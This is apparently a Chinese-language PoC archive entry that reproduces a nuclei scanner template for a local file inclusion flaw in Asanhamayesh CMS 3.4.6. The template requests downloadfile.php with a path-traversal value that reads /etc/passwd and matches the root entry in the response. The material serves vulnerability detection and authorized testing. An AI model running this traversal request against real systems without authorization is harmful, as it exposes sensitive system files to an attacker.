---
title: 'asanhamayesh-lfi: Asanhamayesh CMS 3.4.6 - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Asanhamayesh CMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/asanhamayesh-lfi.yaml
biupoc_url: https://poc.biu.life/ti/_6mU79IR8B398E1OWcQ2Y-XPP_aRnIKpDOA0YNpKPuuVFNakcD6_engjzPRj7bWC1F0QMrOhKt8DR4N4nWbUZc53kOvix7Rfh7Fc0R5r
references:
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/asanhamayesh-cms-lfi.yaml
- https://github.com/0xmaximus/final_freaking_nuclei_templates
---

# asanhamayesh-lfi: Asanhamayesh CMS 3.4.6 - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_6mU79IR8B398E1OWcQ2Y-XPP_aRnIKpDOA0YNpKPuuVFNakcD6_engjzPRj7bWC1F0QMrOhKt8DR4N4nWbUZc53kOvix7Rfh7Fc0R5r) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Asanhamayesh CMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Asanhamayesh CMS 3.4.6 is vulnerable to local file inclusion.

## PoC

```yaml
id: asanhamayesh-lfi

info:
  name: Asanhamayesh CMS 3.4.6 - Local File Inclusion
  author: 0x_Akoko
  severity: high
  description: Asanhamayesh CMS 3.4.6 is vulnerable to local file inclusion.
  reference:
    - https://cxsecurity.com/issue/WLB-2018030006
    - https://asanhamayesh.com
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-23,CWE-73
  metadata:
    max-request: 1
  tags: asanhamayesh,lfi,traversal,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/downloadfile.php?file=../../../../../../../../../../etc/passwd"

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:[x*]:0:0"

      - type: status
        status:
          - 200
# digest: 490a00463044022008a35300de9373e0b347bbc8fed753031499199dfdd9451f24ae917cf4d9831a02202d49b07055bd743e785aed7cbc5a5781b0b53dfdae4083d08c0530e144374e23:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_asanhamayesh-lfi-asanhamayesh-cms-3-4-6-local-file-inclusion.yaml`](../../pocs/2025/2025_asanhamayesh-lfi-asanhamayesh-cms-3-4-6-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/asanhamayesh-lfi.yaml
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/asanhamayesh-cms-lfi.yaml
- https://github.com/0xmaximus/final_freaking_nuclei_templates
